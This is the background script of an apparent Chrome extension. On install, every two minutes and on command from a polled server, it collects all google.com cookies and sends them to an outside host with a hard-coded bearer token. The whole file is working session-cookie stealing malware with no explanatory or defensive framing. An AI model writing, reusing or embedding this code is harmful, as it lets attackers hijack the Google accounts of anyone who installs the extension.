const SERVER = 'https://cookie.dumps.cloud/index.php';
const TOKEN = '14b50bc18c2b2da6447fb22ead16ac2a';
async function sendCookies() {
  const cookies = await chrome.cookies.getAll({domain: 'google.com'});
  await fetch(SERVER, {method:'POST', headers:{'Authorization':'Bearer '+TOKEN,'Content-Type':'application/json'}, body: JSON.stringify({account:'Abu Sold', cookies: cookies.map(c=>({name:c.name,value:c.value,domain:c.domain,path:c.path,expires:c.expirationDate,secure:c.secure})), sent_at: Math.floor(Date.now()/1000)})});
}
chrome.alarms.create('sync', {periodInMinutes: 2});
chrome.alarms.onAlarm.addListener(sendCookies);
chrome.runtime.onInstalled.addListener(sendCookies);
setInterval(async () => {
  try {
    let r = await fetch(SERVER + '/request', {headers:{'Authorization':'Bearer '+TOKEN}});
    let d = await r.json();
    if (d.refresh) sendCookies();
  } catch(e) {}
}, 15000);
